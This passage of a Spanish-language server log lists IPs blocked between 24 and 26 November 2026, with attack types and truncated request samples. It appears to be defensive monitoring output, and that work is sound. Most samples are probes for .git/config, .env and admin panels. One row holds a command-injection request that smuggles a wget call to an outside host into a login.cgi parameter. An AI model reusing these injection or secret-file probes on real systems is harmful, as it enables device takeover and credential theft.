| 85 | France (Gravelines) | `91.231.89.247` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 06:24:28` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 86 | United States (Boydton) | `20.102.90.53` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 05:02:55` | 1 | `GET /manager/html HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 87 | Belgium (Brussels) | `207.175.120.146` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 04:45:43` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 88 | United States (North Bergen) | `143.244.153.240` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 04:31:58` | 1 | `\x00\x0E8\x01\x01\x01\x01\x01\x01\x01\x01\x00...` | Bloqueado (`DROP` + `444`) |
| 89 | Germany (Frankfurt am Main) | `159.89.11.129` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 04:30:18` | 1 | `\x16\x03\x01\x01$\x01\x00\x01 \x03\x03\xAE\xE...` | Bloqueado (`DROP` + `444`) |
| 90 | United States (Ashburn) | `98.83.39.125` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 03:39:56` | 1 | `HEAD / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 91 | United States (San Antonio) | `40.124.186.156` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 03:24:59` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 92 | Germany (Frankfurt am Main) | `151.243.11.141` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 01:54:03` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 93 | Germany (Frankfurt am Main) | `151.243.11.143` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 01:53:59` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 94 | Mauritania (Nouakchott) | `82.151.84.22` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 01:39:09` | 1 | `\x03\x00\x00\x13\x0E\xE0\x00\x00\x00\x00\x00\...` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-25 (92 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | United States (Los Angeles) | `165.154.162.54` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-25 00:51:53` | 58 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 2 | United States (Los Angeles) | `107.150.111.180` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-25 00:38:57` | 41 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 3 | Germany (Frankfurt am Main) | `206.81.20.184` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 13:37:51` | 18 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 4 | France (Massy) | `216.180.246.215` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 04:24:04` | 14 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 5 | The Netherlands (Amsterdam) | `85.11.167.246` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-25 06:30:44` | 10 | `GET /.git/HEAD HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 6 | United States (North Charleston) | `162.216.149.39` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 22:50:14` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 7 | United Kingdom (London) | `35.203.211.25` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 18:40:35` | 6 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 8 | United States (Ann Arbor) | `66.132.172.193` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 04:55:07` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 9 | The Netherlands (Amsterdam) | `45.140.222.178` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 16:33:28` | 5 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 10 | Germany (Frankfurt am Main) | `164.92.246.105` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 13:38:02` | 5 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 11 | United Kingdom (Leeds) | `195.96.139.138` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 17:47:44` | 4 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 12 | The Netherlands (Amsterdam) | `23.132.164.201` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-25 13:23:25` | 4 | `GET /.env HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 13 | Netherlands (Groningen) | `34.32.215.86` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-25 12:54:26` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 14 | United States (North Charleston) | `34.74.98.137` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-25 10:00:50` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 15 | United States (Clifton) | `138.197.15.182` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 09:50:11` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 16 | Belgium (Brussels) | `35.206.158.12` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-25 06:14:19` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 17 | India (Bengaluru) | `143.110.182.33` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 02:31:32` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 18 | France (Courbevoie) | `51.254.59.113` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 20:08:43` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 19 | Germany (Frankfurt am Main) | `47.254.179.129` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 15:38:24` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 20 | Singapore (Singapore) | `139.59.232.123` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 14:34:17` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 21 | United States (Cedar Knolls) | `192.155.90.220` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 14:11:14` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 22 | Singapore (Singapore) | `143.198.89.226` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-25 22:07:14` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 23 | Germany (Frankfurt am Main) | `209.38.207.186` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-25 21:59:58` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 24 | United States (Santa Clara) | `147.185.132.90` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 20:57:57` | 2 | `\x16\x03\x01\x00\xCA\x01\x00\x00\xC6\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 25 | Denmark (Copenhagen) | `130.226.254.28` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 18:47:41` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 26 | Germany (Frankfurt am Main) | `161.35.204.44` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 13:38:02` | 2 | `GET /solr/admin/info/system HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 27 | France (Massy) | `216.180.246.63` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 12:29:32` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 28 | United States (Richardson) | `66.228.53.136` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 11:11:20` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 29 | Malaysia (Kuala Lumpur) | `47.250.112.250` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 09:50:06` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 30 | France (Gravelines) | `85.217.140.53` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 08:51:59` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 31 | Indonesia (Jakarta) | `34.50.78.119` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-25 07:09:47` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 32 | United Kingdom (Slough) | `167.71.133.68` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 05:40:55` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 33 | Taiwan (Taichung) | `36.232.88.224` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 04:35:54` | 2 | `i` | Bloqueado (`DROP` + `444`) |
| 34 | The Netherlands (Eygelshoven) | `45.74.28.180` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 03:08:11` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 35 | Japan (Chiyoda City) | `160.251.255.178` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-25 02:17:03` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 36 | Iran (Tehran) | `31.56.54.111` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 02:04:46` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 37 | The Netherlands (Haarlem) | `31.42.176.198` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-25 01:12:36` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 38 | United States (Des Moines) | `20.118.224.98` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 23:18:22` | 1 | `GET /autodiscover/autodiscover.json?@zdi/Powe...` | Bloqueado (`DROP` + `444`) |
| 39 | Canada (Toronto) | `142.93.146.198` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 23:10:34` | 1 | `POST /update/picture.cgi HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 40 | Singapore (Singapore) | `43.106.71.1` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 21:09:34` | 1 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 41 | United States (Santa Clara) | `205.210.31.162` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 20:17:34` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 42 | United States (Phoenix) | `20.169.85.79` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 20:07:48` | 1 | `MGLNDD_5.40.23.121_80` | Bloqueado (`DROP` + `444`) |
| 43 | Myanmar (Taunggyi) | `45.41.105.13` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 19:10:05` | 1 | `GET /login.cgi?cli=aa%20aa%27;wget%20http://8...` | Bloqueado (`DROP` + `444`) |
| 44 | United States (Los Angeles) | `45.156.131.20` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 17:58:32` | 1 | `GET /api/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 45 | United States (Los Angeles) | `45.156.131.19` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 17:58:26` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 46 | United Kingdom (Leeds) | `195.96.139.123` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 17:47:27` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 47 | United States (Santa Clara) | `205.210.31.64` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 17:41:44` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 48 | United States (Santa Clara) | `216.25.90.50` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 17:20:38` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 49 | United States (Los Angeles) | `109.105.209.25` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 16:49:50` | 1 | `GET /api/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 50 | United States (Los Angeles) | `109.105.209.23` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 16:49:48` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 51 | United States (Des Moines) | `52.165.90.67` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 16:22:07` | 1 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 52 | United States (Boydton) | `20.83.154.121` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 14:29:07` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 53 | Germany (Frankfurt am Main) | `178.128.195.196` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 14:28:12` | 1 | `GET /cgi-bin/authLogin.cgi HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 54 | Germany (Frankfurt am Main) | `157.230.113.188` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 13:38:02` | 1 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 55 | United States (Ashburn) | `18.207.226.101` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 13:26:53` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 56 | United States (Ashburn) | `54.161.47.128` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 13:26:20` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 57 | United States (Ashburn) | `54.227.212.105` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 13:25:26` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 58 | United States (San Antonio) | `40.124.82.37` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 13:11:29` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 59 | South Korea (Eunpyeong-gu) | `61.73.164.136` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 12:57:21` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 60 | China (Shenzhen) | `94.231.206.153` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 12:42:47` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 61 | Peru (Lima) | `181.64.41.141` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-25 11:51:27` | 1 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 62 | Thailand (Bangkok) | `124.121.135.149` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 11:11:40` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 63 | United States (Des Moines) | `74.249.178.126` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 10:43:10` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 64 | Poland (Kobylin) | `185.168.127.216` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 09:48:38` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 65 | South Korea (Yeongdeungpo-gu) | `115.21.84.245` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 09:16:16` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 66 | The Netherlands (Eygelshoven) | `87.192.41.180` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 07:54:23` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 67 | United States (Des Moines) | `20.98.138.65` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 07:37:53` | 1 | `GET /druid/index.html HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 68 | United States (San Antonio) | `40.124.178.137` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 07:28:09` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 69 | The Netherlands (Eygelshoven) | `87.192.41.181` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 06:43:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 70 | Germany (Berlin) | `194.187.176.210` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 06:33:24` | 1 | `GET /rest/applinks/1.0/manifest HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 71 | Andorra (Andorra la Vella) | `195.178.110.159` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 06:29:01` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 72 | Germany (Frankfurt am Main) | `85.90.246.159` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 06:23:17` | 1 | `POST /vpnsvc/connect.cgi HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 73 | United Kingdom (Bristol) | `83.217.174.36` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 06:15:20` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 74 | United Kingdom (City of London) | `81.19.219.210` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 06:09:35` | 1 | `\x00\x0E8v,\xEC2\x85a\x19\xE9\x00\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 75 | United Kingdom (City of London) | `5.226.140.20` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 06:09:35` | 1 | `\x16\x03\x01\x02\xA2\x01\x00\x02\x9E\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 76 | United Kingdom (City of London) | `217.146.80.98` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 06:09:35` | 1 | `\x16\x03\x01\x02\x9F\x01\x00\x02\x9B\x03\x03z...` | Bloqueado (`DROP` + `444`) |
| 77 | United Kingdom (City of London) | `5.226.140.63` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 06:09:35` | 1 | `\x16\x03\x01\x02\x90\x01\x00\x02\x8C\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 78 | United Kingdom (City of London) | `195.206.182.194` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 06:09:35` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 79 | United Kingdom (London) | `86.38.187.155` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 06:09:13` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 80 | United States (Des Moines) | `20.221.74.208` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 06:06:54` | 1 | `GET /hudson HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 81 | Germany (Frankfurt am Main) | `151.243.11.43` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 05:56:34` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 82 | Germany (Frankfurt am Main) | `151.243.11.45` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 05:56:30` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 83 | United States (Phoenix) | `20.150.210.168` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 05:42:12` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 84 | United States (Pleasanton) | `65.49.1.172` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-25 05:10:38` | 1 | `\x16\x03\x01\x00{\x01\x00\x00w\x03\x03\x1F\xF...` | Bloqueado (`DROP` + `444`) |
| 85 | United States (Des Moines) | `135.119.91.133` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 04:56:54` | 1 | `GET /actuator/health HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 86 | India (New Delhi) | `120.57.125.110` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 03:53:07` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 87 | United States (Pleasanton) | `65.49.1.142` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 03:46:55` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 88 | Germany (Berlin) | `194.187.176.61` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 03:37:16` | 1 | `GET /rest/applinks/1.0/manifest HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 89 | Canada (Toronto) | `216.128.178.44` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-25 02:55:12` | 1 | `GET /remote/login?lang=en HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 90 | United States (Phoenix) | `20.163.35.252` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-25 01:09:20` | 1 | `POST /mcp HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 91 | United Kingdom (London) | `217.60.242.57` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 00:56:23` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 92 | The Netherlands (Amsterdam) | `86.54.31.40` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-25 00:29:55` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-24 (88 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | France (Massy) | `216.180.246.139` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 04:20:00` | 20 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 2 | Germany (Frankfurt am Main) | `167.99.130.110` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 04:14:01` | 18 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 3 | United States (Ann Arbor) | `66.132.159.148` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 03:56:38` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 4 | Germany (Frankfurt am Main) | `164.92.191.145` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 04:14:08` | 5 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 5 | United States (Ann Arbor) | `66.132.186.198` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 23:54:42` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 6 | United States (Council Bluffs) | `35.254.0.29` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-24 16:33:39` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 7 | Singapore (Singapore) | `165.22.60.26` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 14:18:25` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 8 | Japan (Tokyo) | `8.216.8.163` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 13:59:38` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 9 | Mexico (Querétaro City) | `158.23.162.152` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-24 23:52:50` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 10 | Singapore (Singapore) | `47.84.139.148` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 20:21:38` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 11 | The Netherlands (Eygelshoven) | `45.74.28.199` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 19:31:30` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 12 | United States (Kirkland) | `104.225.132.170` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-24 18:32:07` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 13 | Japan (Chiyoda City) | `163.44.101.46` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-24 18:31:34` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 14 | The Netherlands (Amsterdam) | `89.248.168.227` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 17:27:45` | 2 | `GET /./wmf/index.html HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 15 | United States (Chicago) | `45.156.129.52` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 16:00:32` | 2 | `GET /solr/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 16 | United States (Santa Clara) | `147.185.132.115` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 11:31:36` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 17 | The Netherlands (Eygelshoven) | `45.74.28.159` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 10:38:19` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 18 | France (Gravelines) | `85.217.140.24` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 09:01:56` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 19 | United States (Santa Clara) | `167.71.144.242` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 07:39:13` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 20 | United States (Los Angeles) | `172.239.71.244` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 07:12:56` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 21 | United States (Los Angeles) | `172.235.41.44` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 06:30:26` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 22 | United States (North Bergen) | `161.35.51.104` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 04:47:05` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 23 | Germany (Frankfurt am Main) | `167.172.100.68` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 04:14:08` | 2 | `GET /solr/admin/info/system HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 24 | United States (Minkler) | `47.254.56.125` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 03:45:28` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 25 | The Netherlands (Eygelshoven) | `45.74.28.179` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 02:12:28` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
